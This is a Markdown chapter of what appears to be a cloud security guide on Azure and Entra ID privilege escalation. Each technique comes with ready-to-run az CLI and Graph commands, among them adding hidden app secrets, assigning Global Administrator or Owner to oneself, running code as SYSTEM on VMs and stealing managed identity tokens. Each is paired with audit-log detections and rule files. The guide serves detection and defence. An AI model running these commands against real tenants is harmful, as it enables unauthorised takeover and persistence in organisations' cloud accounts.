# 5. Privilege escalation

Each technique: the condition you need, the command, and what the defender sees.

## Entra ID

### App owner: add a secret, become the app
**Need:** owner of an app or service principal that has strong permissions.
```bash
az ad app credential reset --id <APP_ID> --append --display-name "<NAME>"
az ad sp credential reset --id <APP_ID> --append
```
`--append` keeps existing secrets, so nothing breaks and nobody notices. Then log in as the service principal (see [02-auth-and-tokens.md](02-auth-and-tokens.md)).

**Detect:** `AuditLogs` "Update application – Certificates and secrets management" or "Add service principal credentials". Rule: [azure-entra/sigma/azure_app_credentials_added.yml](../../azure-entra/sigma/azure_app_credentials_added.yml). Best version, key added then used within 15 minutes: [threat-hunting-azure/spl/h3_new_app_key_used_within_15min.spl](../../threat-hunting-azure/spl/h3_new_app_key_used_within_15min.spl)

### RoleManagement.ReadWrite.Directory: assign yourself a directory role
**Need:** an identity with this Graph application permission.
```bash
az rest --method post --uri "https://graph.microsoft.com/v1.0/roleManagement/directory/roleAssignments" \
  --headers "Content-Type=application/json" \
  --body '{"principalId":"<PRINCIPAL_ID>","roleDefinitionId":"62e90394-69f5-4237-9190-012177145e10","directoryScopeId":"/"}'
```
`62e90394-...` is Global Administrator.

**Detect:** `AuditLogs` "Add member to role", actor is a service principal. Rule: [azure-entra/sigma/azure_role_or_app_role_assigned.yml](../../azure-entra/sigma/azure_role_or_app_role_assigned.yml)

### AppRoleAssignment.ReadWrite.All: grant yourself any Graph permission
**Need:** an identity with this Graph application permission.
```bash
az rest --method post --uri "https://graph.microsoft.com/v1.0/servicePrincipals/<GRAPH_SP_OBJECT_ID>/appRoleAssignedTo" \
  --headers "Content-Type=application/json" \
  --body '{"principalId":"<MY_SP_OBJECT_ID>","resourceId":"<GRAPH_SP_OBJECT_ID>","appRoleId":"<APP_ROLE_ID>"}'
```
Grant `RoleManagement.ReadWrite.Directory` to yourself, then use the technique above.

**Detect:** `AuditLogs` "Add app role assignment to service principal". Same rule as above.

### Scoped admin over an Administrative Unit: reset a password
**Need:** a role like User Administrator or Helpdesk Administrator scoped to an AU.
```bash
az ad user update --id <UPN> --password '<NEW_PASSWORD>' --force-change-password-next-sign-in false
```

**Detect:** `AuditLogs` "Reset user password", actor not in the helpdesk team, or target is a privileged account.

### Dynamic group membership
**Need:** a dynamic group whose rule uses an attribute you can control (for example your own profile field or an invited guest's mail).
Set the attribute, wait for membership to update, inherit the group's access.

**Detect:** `AuditLogs` "Update user" on the attribute used in the rule, followed by "Add member to group" for a dynamic group. The membership change is made by a system service, not an admin, so correlate it with the attribute change before it.

## Azure Resource Manager

### roleAssignments/write: make yourself Owner
**Need:** Owner, User Access Administrator, RBAC Administrator, or a custom role with `Microsoft.Authorization/roleAssignments/write`.
```bash
az role assignment create --assignee <PRINCIPAL_ID> --role Owner --scope /subscriptions/<SUB>
```

**Detect:** `AzureActivity` `MICROSOFT.AUTHORIZATION/ROLEASSIGNMENTS/WRITE`. Self assignment: [azure-arm/kql/role_self_assignment.kql](../../azure-arm/kql/role_self_assignment.kql), [azure-arm/spl/role_self_assignment.spl](../../azure-arm/spl/role_self_assignment.spl). Custom roles with this permission: [azure-arm/sigma/azure_custom_role_with_role_assignment_write.yml](../../azure-arm/sigma/azure_custom_role_with_role_assignment_write.yml)

### VM Run Command: code as SYSTEM or root
**Need:** `Microsoft.Compute/virtualMachines/runCommand/action` (Contributor has it).
```bash
az vm run-command invoke -g <RG> -n <VM> --command-id RunPowerShellScript --scripts "whoami"
az vm run-command invoke -g <RG> -n <VM> --command-id RunShellScript --scripts "id"
```
From there, steal the VM's managed identity token from IMDS.

**Detect:** `AzureActivity` `MICROSOFT.COMPUTE/VIRTUALMACHINES/RUNCOMMAND/ACTION`. On the host, the Run Command agent spawning shells.

### Automation runbook: code as the Automation identity
**Need:** write access to an Automation Account, or a runbook that executes its input.
```bash
az automation runbook create --automation-account-name <AA> -g <RG> -n <RB> --type PowerShell
az automation runbook replace-content --automation-account-name <AA> -g <RG> -n <RB> --content @payload.ps1
az automation runbook publish --automation-account-name <AA> -g <RG> -n <RB>
az automation runbook start --automation-account-name <AA> -g <RG> -n <RB>
```
Inside the runbook: `Connect-AzAccount -Identity`, then `Get-AzAccessToken`.

**Detect:** `AzureActivity` runbook writes and `MICROSOFT.AUTOMATION/AUTOMATIONACCOUNTS/JOBS/WRITE` from a new caller. Token-like output in job streams: [azure-entra/kql/05b_runbook_token_in_output.kql](../../azure-entra/kql/05b_runbook_token_in_output.kql)

### Logic App HTTP trigger
**Need:** permission to read the trigger callback URL (`listCallbackUrl`).
```bash
az rest --method post --uri "https://management.azure.com/subscriptions/<SUB>/resourceGroups/<RG>/providers/Microsoft.Logic/workflows/<LA>/triggers/<TRIGGER>/listCallbackUrl?api-version=2016-06-01" --query value -o tsv
curl -s -X POST "<CALLBACK_URL>" -H "Content-Type: application/json" -d '{...}'
```
The callback URL carries a SAS signature. Anyone holding it can run the workflow, with the workflow's identity.

**Detect:** `AzureActivity` `MICROSOFT.LOGIC/WORKFLOWS/TRIGGERS/LISTCALLBACKURL/ACTION`. It is an action, so it is logged, and outside of deployments it is rare.

### Managed identity token, then a data plane role
**Need:** code execution where a managed identity lives (VM, App Service, runbook).
Take the token for the right audience (`storage.azure.com`, `vault.azure.net`) and call the data plane directly.

**Detect:** token used from outside Azure: [azure-entra/kql/05_mi_token_outside_azure.kql](../../azure-entra/kql/05_mi_token_outside_azure.kql). Best control: storage and Key Vault firewalls or private endpoints.

### Storage keys
**Need:** `listKeys/action` on a storage account.
```bash
az storage account keys list -n <SA>
```
A key gives full data access and ignores RBAC.

**Detect:** `AzureActivity` `MICROSOFT.STORAGE/STORAGEACCOUNTS/LISTKEYS/ACTION`. Better: disable shared key access on the account.
